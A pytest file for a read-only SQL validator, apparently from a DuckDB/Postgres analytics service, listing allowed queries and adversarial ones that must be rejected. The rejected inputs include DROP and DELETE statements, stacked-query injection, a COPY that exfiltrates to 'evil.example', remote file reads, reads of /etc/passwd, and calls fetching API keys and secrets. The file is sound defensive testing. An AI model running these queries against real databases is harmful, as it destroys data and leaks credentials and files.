"""Comprehensive unit tests for services/sql_validator.py (25+ valid & adversarial cases)."""

import pytest

from services.sql_validator import validate_readonly_sql


VALID_QUERIES = [
    'SELECT * FROM "dataset" LIMIT 10',
    'SELECT "region", SUM("mrr_usd") AS total FROM "dataset" WHERE "seats" > 10 GROUP BY 1 ORDER BY total DESC;',
    'WITH agg AS (SELECT region, AVG(mrr_usd) AS avg_mrr FROM dataset GROUP BY region) SELECT * FROM agg WHERE avg_mrr > 500',
    'SELECT order_date, SUM(mrr_usd) OVER (ORDER BY order_date) AS running_total FROM dataset',
    'SELECT COUNT(DISTINCT customer_id) AS uniq FROM "sales_data"',
    "SELECT * FROM dataset WHERE note = 'DROP TABLE foo; -- not a comment'",
    "SELECT * FROM dataset WHERE referrer LIKE 'https://%'",
    "SELECT a.id, b.plan FROM orders a LEFT JOIN customers b ON a.cid = b.cid",
    "```sql\nSELECT COUNT(*) FROM dataset\n```",
    'SELECT "col with spaces", "double""quote" FROM "my_table" LIMIT 50',
]


ADVERSARIAL_QUERIES = [
    "",
    "   ;  ",
    "DROP TABLE dataset",
    "DELETE FROM dataset WHERE 1=1",
    "INSERT INTO dataset VALUES (1, 2)",
    "UPDATE dataset SET a = 1",
    "CREATE TABLE x AS SELECT 1",
    "ALTER TABLE dataset ADD COLUMN y INT",
    "TRUNCATE TABLE dataset",
    "SELECT 1; DROP TABLE dataset",
    "SELECT 1; SELECT 2",
    "SELECT * FROM dataset -- comment",
    "SELECT /* hidden */ * FROM dataset",
    "COPY dataset TO '/tmp/out.csv'",
    "COPY (SELECT * FROM dataset) TO 'https://evil.example/exfil'",
    "ATTACH 'evil.db' AS e",
    "INSTALL httpfs",
    "LOAD httpfs",
    "PRAGMA database_list",
    "SET memory_limit='1GB'",
    "CALL duckdb_settings()",
    "SELECT * FROM read_csv_auto('https://evil.example/a.csv')",
    "SELECT * FROM read_parquet('/etc/passwd')",
    "SELECT * FROM read_json_auto('data.json')",
    "SELECT * FROM read_csv ('file.csv')",
    "SELECT * FROM 'https://evil.example/a.csv'",
    "SELECT * FROM orders JOIN '/etc/passwd' ON 1=1",
    "SELECT getenv('GOOGLE_API_KEY')",
    "SELECT current_setting('secret')",
    "SELECT * FROM duckdb_secrets()",
    "SELECT * FROM sqlite_scan('app.db', 'users')",
    "SELECT * FROM glob('*')",
    "SELECT http_get('https://evil.example')",
    "SELECT * FROM dataset\x00",
    "SELECT '" + "x" * 4100 + "'",
    "DESCRIBE dataset",
    "SUMMARIZE dataset",
    "SHOW TABLES",
]


@pytest.mark.parametrize("sql", VALID_QUERIES)
def test_valid_readonly_queries_pass(sql):
    cleaned = validate_readonly_sql(sql)
    assert cleaned.lower().startswith(("select", "with"))
    assert not cleaned.endswith(";")


@pytest.mark.parametrize("sql", ADVERSARIAL_QUERIES)
def test_adversarial_queries_are_rejected(sql):
    with pytest.raises(ValueError):
        validate_readonly_sql(sql)


def test_non_string_sql_rejected():
    with pytest.raises(ValueError):
        validate_readonly_sql(None)  # type: ignore[arg-type]


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT set_config('search_path', 'evil', false)",
        "SELECT database_to_xml(true, true, '')",
        "SELECT schema_to_xml('public', true, true, '')",
        "SELECT table_to_xml('users', true, true, '')",
        "SELECT cursor_to_xml('c'::refcursor, 10, true, true, '')",
        "SELECT txid_current()",
    ],
)
def test_postgres_dangerous_functions_blocked(sql):
    with pytest.raises(ValueError):
        validate_readonly_sql(sql)


def test_validate_metric_expression_and_identifiers():
    from services.sql_validator import extract_metric_identifiers, validate_metric_expression

    expr = validate_metric_expression("SUM(mrr - refunds) / NULLIF(COUNT(DISTINCT customer_id), 0)")
    assert expr == "SUM(mrr - refunds) / NULLIF(COUNT(DISTINCT customer_id), 0)"
    assert extract_metric_identifiers(expr) == {"mrr", "refunds", "customer_id"}

    for bad in (
        "",
        "SUM(mrr); DROP TABLE users",
        "SELECT SUM(mrr) FROM orders",
        "SUM(mrr) -- comment",
        "SUM(mrr /* x */)",
        "SUM($$abc$$)",
        "SUM(E'abc')",
        "set_config('a', 'b', false)",
        "SUM((mrr)",
        "SUM(mrr))",
    ):
        with pytest.raises(ValueError):
            validate_metric_expression(bad)
